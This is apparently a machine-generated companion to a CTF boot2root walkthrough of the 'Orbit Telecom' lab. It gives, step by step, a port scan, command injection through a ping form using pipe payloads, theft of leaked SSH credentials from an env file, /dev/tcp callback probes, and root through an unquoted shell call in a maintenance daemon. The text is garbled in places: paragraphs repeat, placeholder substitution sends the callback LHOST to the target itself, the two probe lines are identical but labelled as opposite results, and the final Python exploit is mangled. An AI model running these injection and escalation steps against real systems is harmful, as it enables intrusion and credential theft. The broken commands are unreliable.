# Orbit Telecom — Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CF79A7E452DBE288`
> Repository: Nate-br/ethiopian-ctf-writeups
> Original path: BunaByte/misc/Orbit Telecom — Boot2Root.md
> Source: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/misc/Orbit%20Telecom%20—%20Boot2Root.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** BunaByte
**Difficulty:** 

## Description

Bring up the tunnel, then ping the target. Do this before anything else: the target can NOT reach my tunnel address. So any callback must go to the lab LHOST {target_ip}, not to the tunnel IP.

## Concept

Bring up the tunnel, then ping the target. Do this before anything else: the target can NOT reach my tunnel address. So any callback must go to the lab LHOST {target_ip}, not to the tunnel IP.

## Objective

Reproduce the documented solution for Orbit Telecom — Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 0 — Tunnel and LHOST check
- Step 0 — Tunnel and LHOST check (command 2)
- Step 1 — Port scan
- Step 3 — Staff console, then command injection

## Tools

nmap, curl, python, file

## Phases

### analysis: Step 0 — Tunnel and LHOST check

Bring up the tunnel, then ping the target. Do this before anything else: the target can NOT reach my tunnel address. So any callback must go to the lab LHOST {target_ip}, not to the tunnel IP.

Documented artifact:
sudo wg-quick up buna-lab
sudo wg show buna-lab          # want: latest handshake + received > 0
ping -c 2 {target_ip}

### analysis: Step 0 — Tunnel and LHOST check (command 2)

Bring up the tunnel, then ping the target. Do this before anything else: the target can NOT reach my tunnel address. So any callback must go to the lab LHOST {target_ip}, not to the tunnel IP.

Documented artifact:
# from the target, via the RCE once you have it:
bash -c 'echo probe > /dev/tcp/{target_ip}/8000'   # works
bash -c 'echo probe > /dev/tcp/{target_ip}/8000'    # Network is unreachable

### recon: Step 1 — Port scan

Three ports. Redis should never be reachable from outside — that is the "cache never meant to be reachable from outside" from the brief.

```bash
nmap -Pn -p- -T4 --min-rate 1200 --max-retries 1 {target_ip}
```

**Expected:** PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
6379/tcp open  redis

### exploitation: Step 3 — Staff console, then command injection

Log in and keep the session cookie: Redirects to /console/diag with a noc= cookie. The tool just runs ping, so try breaking out of it: Output: uid=999(www) gid=999(www) groups=999(www) Only | works. The app strips ; and & and nothing else — its own source says so: A blacklist of two characters is not a filter. Newlines, |, $() and backticks all get through.

```bash
curl -s -i -c cookies.txt -X POST \
  --data-urlencode 'username=noc-admin' --data-urlencode 'password=<REDACTED_SECRET>' \
  http://{target_ip}/console/login
```

**Expected:** Output: uid=999(www) gid=999(www) groups=999(www) Only | works.

### exploitation: Step 3 — Staff console, then command injection (command 2)

Log in and keep the session cookie: Redirects to /console/diag with a noc= cookie. The tool just runs ping, so try breaking out of it: Output: uid=999(www) gid=999(www) groups=999(www) Only | works. The app strips ; and & and nothing else — its own source says so: A blacklist of two characters is not a filter. Newlines, |, $() and backticks all get through.

```bash
curl -s -b cookies.txt -X POST --data-urlencode 'host=127.0.0.1|id' \
  http://{target_ip}/console/diag
```

**Expected:** Output: uid=999(www) gid=999(www) groups=999(www) Only | works.

### exploitation: Step 3 — Staff console, then command injection (command 3)

Log in and keep the session cookie: Redirects to /console/diag with a noc= cookie. The tool just runs ping, so try breaking out of it: Output: uid=999(www) gid=999(www) groups=999(www) Only | works. The app strips ; and & and nothing else — its own source says so: A blacklist of two characters is not a filter. Newlines, |, $() and backticks all get through.

Documented artifact:
host = host.replace(";", "").replace("&", "")
subprocess.run(f"ping -c 1 -W 1 {host}", shell=True, ...)

**Expected:** Output: uid=999(www) gid=999(www) groups=999(www) Only | works.

### analysis: Step 4 — www reads the deployment env, which leaks the noc SSH login

The file is www:www 0640, so the web user can read it. That is the step from a web shell to a real user.

```bash
cat /opt/orbit/app.env
```

### analysis: Step 4 — www reads the deployment env, which leaks the noc SSH login (command 2)

The file is www:www 0640, so the web user can read it. That is the step from a web shell to a real user.

Documented artifact:
REDIS_HOST=127.0.0.1
NOC_SSH_USER=noc
NOC_SSH_PASS=Orb1t-Noc!2026

### analysis: Step 4 — www reads the deployment env, which leaks the noc SSH login (command 3)

The file is www:www 0640, so the web user can read it. That is the step from a web shell to a real user.

Documented artifact:
sshpass -p 'Orb1t-Noc!2026' ssh noc@{target_ip}     # or use paramiko
id                            # uid=1000(noc) gid=1000(noc) groups=1000(noc)
cat /home/noc/user.txt        # [REDACTED]

### analysis: Step 5 — noc to root via the maintenance daemon

The brief said a maintenance daemon keeps the logs tidy, running as root. That is /opt/orbit/maintd.py, running as root and listening on 127.0.0.1:9000: Two things line up: the token file is root:noc 0640 — the noc group can read it, and we are noc; component is pasted into a shell command with no quoting. Then post to the daemon from the target (it only listens on localhost): /root/root.txt is 0600 root:root, so that output can only come from root.

```python
TOKEN = <REDACTED_SECRET>"/opt/orbit/maint.token").read().strip()
...
# BUG: component name is passed to a shell unquoted.
out = subprocess.run(f"/usr/local/bin/rotate-logs {body.get('component', 'app')}",
                     shell=True, capture_output=True, text=True)
```

**Expected:** output can only come from root.

### analysis: Step 5 — noc to root via the maintenance daemon (command 2)

The brief said a maintenance daemon keeps the logs tidy, running as root. That is /opt/orbit/maintd.py, running as root and listening on 127.0.0.1:9000: Two things line up: the token file is root:noc 0640 — the noc group can read it, and we are noc; component is pasted into a shell command with no quoting. Then post to the daemon from the target (it only listens on localhost): /root/root.txt is 0600 root:root, so that output can only come from root.

```bash
cat /opt/orbit/maint.token
# e3a702c03644560c7c6ad4b70f653846ca8c
```

**Expected:** output can only come from root.

### analysis: Step 5 — noc to root via the maintenance daemon (command 3)

The brief said a maintenance daemon keeps the logs tidy, running as root. That is /opt/orbit/maintd.py, running as root and listening on 127.0.0.1:9000: Two things line up: the token file is root:noc 0640 — the noc group can read it, and we are noc; component is pasted into a shell command with no quoting. Then post to the daemon from the target (it only listens on localhost): /root/root.txt is 0600 root:root, so that output can only come from root.

```bash
python3 - ', json.load(urllib.request.urlopen(req)).get('output'))
PYEOF
```

**Expected:** output can only come from root.

## Source

- Repository: `Nate-br/ethiopian-ctf-writeups`
- Path: `BunaByte/misc/Orbit Telecom — Boot2Root.md`
- Commit: `d4d7fb1eb4726f6088db6b8db57db8802e6d1712`
- URL: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/misc/Orbit%20Telecom%20—%20Boot2Root.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
